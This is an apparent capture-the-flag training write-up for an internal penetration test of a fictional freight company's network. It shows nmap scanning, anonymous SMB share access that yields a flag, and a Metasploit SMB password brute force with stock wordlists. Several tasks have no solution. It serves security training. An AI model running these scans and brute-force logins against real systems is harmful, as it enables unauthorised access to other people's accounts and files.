# Network Based Attacks CTF 1

This lab focuses on applying the network-based attack techniques taught in the course against a small corporate network belonging to Ashcroft Logistics, a freight company. You are dropped onto the network with a Kali Linux workstation and tasked with an internal penetration test: the perimeter host is hardened and filtering, and there is a back-office file server that only accepts/permits connections from the perimeter box. You will work from the outside in, evading the perimeter's filtering, enumerating its services, using what you find to gain footholds, and finally pivoting through the perimeter host to reach the internal server.

## Lab Environment

This is a "Capture the Flag" lab. Capture the Flag (CTF) Labs are interactive challenges that test your skills through real-world scenarios. You'll complete tasks, and apply concepts that you have learned in the course to solve challenges, reinforcing hands-on learning and problem-solving.

Attack Platform: GUI access to a Kali Linux machine

Target Systems:

- target1.ine.local - The perimeter host. Reachable from your Kali box. Runs the filtered diagnostic service, SNMP, and SMB, and is your pivot point into the internal segment.
- The internal file server - Not reachable directly from your Kali box; it accepts file-share connections only from the perimeter host. You must pivot through target1.ine.local to reach it.

## Tools

You may find the following tools useful to complete this lab:

- nmap
- ncat
- nbtscan / nmblookup
- smbclient
- snmpwalk
- hydra
- ssh and proxychains
- Standard Linux command-line utilities

## POC

## Solution

### Task 1: Get the perimeter host to release its diagnostic token

An ordinary scan of the perimeter host reveals little of use. A diagnostic service is listening, but it only responds to connections that present themselves as low-numbered, well-known traffic (like DNS) rather than a random high-numbered source port, anything else is turned away. Work out what source port the service expects your connection to come from, present your connection accordingly, and read the token it returns.

Solution:

as usual, first perform nmap port scanning on target1 to identify what services are running:

```sh
┌──(root㉿INE)-[~]
└─# nmap -Pn -sV -O -T4 target1.ine.local -oN target1_services.txt
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-10-18 10:11 IST
Nmap scan report for target1.ine.local (192.134.171.3)
Host is up (0.000045s latency).
Not shown: 996 closed tcp ports (reset)
PORT    STATE SERVICE     VERSION
22/tcp  open  ssh         OpenSSH 9.6p1 Ubuntu 3ubuntu13.18 (Ubuntu Linux; protocol 2.0)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: ASHCROFT)
199/tcp open  smux        Linux SNMP multiplexer
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: ASHCROFT)
MAC Address: 02:42:C0:86:AB:03 (Unknown)
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.8
Network Distance: 1 hop
Service Info: Host: BR-EDGE01; OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 12.65 seconds
```

### Task 2: Interrogate the host's management layer

The perimeter host is monitored. Its management layer will answer questions once you address it correctly - but it will not respond to the obvious defaults. Recover the value it expects, then pull everything the management layer is willing to disclose. One of those disclosures is a token; another is the name of an account you will want later.

### Task 3: Enumerate the host's file services without credentials

The perimeter host shares files. Some of what it shares is available to anyone who asks, with no authentication at all. Enumerate the file services, identify which of them will talk to an unauthenticated client, and read what was left in the open.

Solution:

from our earlier port scanning, smb is running on port 139 and 445. Okay so basically we'll try to map out what shares are in the smb using smbclient:

```sh
┌──(root㉿INE)-[~]
└─# smbclient -L //target1.ine.local                                                                                                                                                                                                       
Password for [WORKGROUP\root]:

        Sharename       Type      Comment
        ---------       ----      -------
        public          Disk      Public Staff Notices
        backup          Disk      Backup Operators Only
        IPC$            IPC       IPC Service (BR-EDGE01 File Services)
Reconnecting with SMB1 for workgroup listing.

        Server               Comment
        ---------            -------

        Workgroup            Master
        ---------            -------
        ASHCROFT             FILE02
```

we know that there's public share, we try to investigate what's in it:

```sh
┌──(root㉿INE)-[~]
└─# smbclient //target1.ine.local/public
Password for [WORKGROUP\root]:
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Sun Oct 18 10:08:56 2026
  ..                                  D        0  Sun Oct 18 10:08:56 2026
  notice_to_staff.txt                 N      325  Sun Oct 18 10:08:56 2026

                1981311780 blocks of size 1024. 41215076 blocks available
smb: \> get notice_to_staff.txt 
getting file \notice_to_staff.txt of size 325 as notice_to_staff.txt (317.4 KiloBytes/sec) (average 317.4 KiloBytes/sec)
smb: \> ^C

┌──(root㉿INE)-[~]
└─# cat notice_to_staff.txt                                                                 
ASHCROFT LOGISTICS - STAFF NOTICE (PUBLIC)
==========================================
Reminder: the general 'public' share is world-readable. Do NOT place
sensitive files here. Backup Operators: use the restricted 'backup'
share (credentialed access only).

Perimeter self-check token: Flag3_ef6af520e7de4b7b9257c043aba4c088

```

### Task 4: Authenticate to the restricted share

Not everything on the host is public. One share is reserved for a specific account. Between what the management layer told you and what the file services confirm, you know who that account is - now find a way to authenticate as them and read the restricted material. It also tells you where to go next.

Solution:

we have to utilize msfconsole smb_login module to try bruteforcing the creds:

```sh
msf6 auxiliary(scanner/smb/smb_enumshares) > search smb_login

Matching Modules
================

   #  Name                             Disclosure Date  Rank    Check  Description
   -  ----                             ---------------  ----    -----  -----------
   0  auxiliary/scanner/smb/smb_login  .                normal  No     SMB Login Check Scanner


Interact with a module by name or index. For example info 0, use 0 or use auxiliary/scanner/smb/smb_login                                                                                                      

msf6 auxiliary(scanner/smb/smb_enumshares) > use 0
[*] New in Metasploit 6.4 - The CreateSession option within this module can open an interactive session
smsf6 auxiliary(scanner/smb/smb_login) > show options

Module options (auxiliary/scanner/smb/smb_login):

   Name               Current Setting    Required  Description
   ----               ---------------    --------  -----------
   ABORT_ON_LOCKOUT   false              yes       Abort the run when an account lockout i
                                                   s detected
   ANONYMOUS_LOGIN    false              yes       Attempt to login with a blank username
                                                   and password
   BLANK_PASSWORDS    false              no        Try blank passwords for all users
   BRUTEFORCE_SPEED   5                  yes       How fast to bruteforce, from 0 to 5
   CreateSession      false              no        Create a new session for every successf
                                                   ul login
   DB_ALL_CREDS       false              no        Try each user/password couple stored in
                                                    the current database
   DB_ALL_PASS        false              no        Add all passwords in the current databa
                                                   se to the list
   DB_ALL_USERS       false              no        Add all users in the current database t
                                                   o the list
   DB_SKIP_EXISTING   none               no        Skip existing credentials stored in the
                                                    current database (Accepted: none, user
                                                   , user&realm)
   DETECT_ANY_AUTH    false              no        Enable detection of systems accepting a
                                                   ny authentication
   DETECT_ANY_DOMAIN  false              no        Detect if domain is required for the sp
                                                   ecified user
   PASS_FILE                             no        File containing passwords, one per line
   PRESERVE_DOMAINS   true               no        Respect a username that contains a doma
                                                   in name.
   Proxies                               no        A proxy chain of format type:host:port[
                                                   ,type:host:port][...]
   RECORD_GUEST       false              no        Record guest-privileged random logins t
                                                   o the database
   RHOSTS             target1.ine.local  yes       The target host(s), see https://docs.me
                                                   tasploit.com/docs/using-metasploit/basi
                                                   cs/using-metasploit.html
   RPORT              445                yes       The SMB service port (TCP)
   SMBDomain          .                  no        The Windows domain to use for authentic
                                                   ation
   SMBPass                               no        The password for the specified username
   SMBUser                               no        The username to authenticate as
   STOP_ON_SUCCESS    false              yes       Stop guessing when a credential works f
                                                   or a host
   THREADS            1                  yes       The number of concurrent threads (max o
                                                   ne per host)
   USERPASS_FILE                         no        File containing users and passwords sep
                                                   arated by space, one pair per line
   USER_AS_PASS       false              no        Try the username as the password for al
                                                   l users
   USER_FILE                             no        File containing usernames, one per line
   VERBOSE            true               yes       Whether to print output for all attempt
                                                   s


View the full module info with the info, or info -d command.

msf6 auxiliary(scanner/smb/smb_login) > set USER_FILE /usr/share/metasploit-framework/data/wordlists/common_users.txt
USER_FILE => /usr/share/metasploit-framework/data/wordlists/common_users.txt
msf6 auxiliary(scanner/smb/smb_login) > set PASS_FILE /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt
PASS_FILE => /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt
msf6 auxiliary(scanner/smb/smb_login) > set VERBOSE false
VERBOSE => false
msf6 auxiliary(scanner/smb/smb_login) > run

[+] 192.134.171.3:445     - 192.134.171.3:445 - Success: '.\sysadmin:admin'
[+] 192.134.171.3:445     - 192.134.171.3:445 - Success: '.\rooty:admin'
[+] 192.134.171.3:445     - 192.134.171.3:445 - Success: '.\demo:admin'
[+] 192.134.171.3:445     - 192.134.171.3:445 - Success: '.\auditor:admin'
[+] 192.134.171.3:445     - 192.134.171.3:445 - Success: '.\anon:admin'
[+] 192.134.171.3:445     - 192.134.171.3:445 - Success: '.\administrator:admin'
[+] 192.134.171.3:445     - 192.134.171.3:445 - Success: '.\diag:admin'
[*] target1.ine.local:445 - Scanned 1 of 1 hosts (100% complete)
[*] target1.ine.local:445 - Bruteforce completed, 7 credentials were successful.
[*] target1.ine.local:445 - You can open an SMB session with these credentials and CreateSession set to true                                                                            
[*] Auxiliary module execution completed
```

now we try logging in using smbclient:

```sh
┌──(root㉿INE)-[~]
└─# smbclient -L //target1.ine.local -U sysadmin
Password for [WORKGROUP\sysadmin]:

        Sharename       Type      Comment
        ---------       ----      -------
        public          Disk      Public Staff Notices
        backup          Disk      Backup Operators Only
        IPC$            IPC       IPC Service (BR-EDGE01 File Services)
Reconnecting with SMB1 for workgroup listing.

        Server               Comment
        ---------            -------

        Workgroup            Master
        ---------            -------
        ASHCROFT             FILE02
        
```

### Task 5: Reach the internal file server

There is a second server that you cannot reach from where you are standing. However, the internal server trusts your foothold on the perimeter host. Use that foothold to route into the internal server, enumerate what it offers, and read the token held on the share that needs no credentials. Adding to the complexity, the file server may not be accessible by its hostname, you may need to find its IP on the network.

### Task 6: Break into the restricted database share

The internal server keeps its database exports behind a credentialed share. The credentials for it are closer than you think - you passed them on the way in. Authenticate to the restricted share and recover the final token.
